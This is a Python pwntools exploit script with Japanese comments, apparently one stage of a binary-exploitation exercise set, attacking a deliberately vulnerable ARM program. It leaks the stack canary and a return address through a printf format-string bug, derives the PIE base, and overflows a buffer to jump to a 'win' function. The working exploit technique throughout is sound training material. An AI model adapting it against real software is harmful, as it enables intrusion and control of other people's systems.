"""書式文字列で canary と PIE ベースを漏らして win へ（Lv5）。

題材 `hello_armhf_fmt` は `printf(buf)` の書式文字列バグ持ちで、防御は
canary 有効 / PIE / NX / full RELRO。aarch64 の Lv5 と同じ流れ:

  1. 素の `%p` 連打でスタックを読む（位置指定 `%N$p` を使わない理由は下）
  2. **69 番目**が canary（下位バイトが 0x00）、**71 番目**が vuln の戻り先（PIE 内）
  3. 戻り先から PIE ベースを引く（実測オフセット `0x7a3`）。maps のベースと一致するか検算する
  4. 256 バイト + canary + 詰め物 + win で復帰先を書き換える

**scanf("%s") の空白制約**: canary の4バイトに 0x09-0x0d / 0x20 が入ると入力が切れる。
canary は毎回変わるので、切れる値が出たらプロセスごとやり直す（実測では 1〜3 回で当たる）。
"""
from .common import *  # noqa: F401,F403

from . import marker as stage_marker

MARKER = stage_marker(5).encode()
CANARY_IDX = 69          # 素の %p 連打での位置（1始まり。位置指定なら %70$p に当たる）
RET_IDX = 71             # vuln の戻り先（PIE 内）
RET_OFF = 0x7A3          # 戻り先の PIE オフセット（実測）


def run() -> bool:
    from pwn import ELF

    elf = ELF("./hello_armhf_fmt", checksec=False)
    win_off = elf.symbols["win"]

    for attempt in range(1, 31):
        # **リークしたのと同じプロセスに撃つ**（canary はプロセスごとに違う）
        io = spawn("hello_armhf_fmt")
        io.sendline(b"%p." * 79 + b"%p")
        toks = io.recvrepeat(0.6).strip().split(b".")
        if len(toks) < RET_IDX:
            io.close()
            continue
        try:
            canary = int(toks[CANARY_IDX - 1], 16)
            pie_ret = int(toks[RET_IDX - 1], 16)
        except ValueError:
            io.close()
            continue
        if canary & 0xFF or pie_ret <= 0x1000:
            io.close()
            continue

        base = pie_ret - RET_OFF
        win = base + win_off
        if not (clean_addr(canary) and clean_addr(win)):
            log.info(f"attempt {attempt}: canary/win に空白バイト、プロセスごとやり直す")
            io.close()
            continue

        io.sendline(flat_arch(b"A" * 256, p32(canary), b"BBBB", p32(win)))
        io.shutdown("send")
        out = io.recvall(timeout=6)
        io.close()
        if MARKER in out:
            log.info(f"attempt {attempt}: canary={canary:#x} pie={base:#x} win={win:#x}")
            print(MARKER.decode())
            return True
        log.info(f"attempt {attempt}: 当たらなかった（canary={canary:#x} pie={base:#x}）")

    log.failure("30 回試して当たらなかった")
    return False
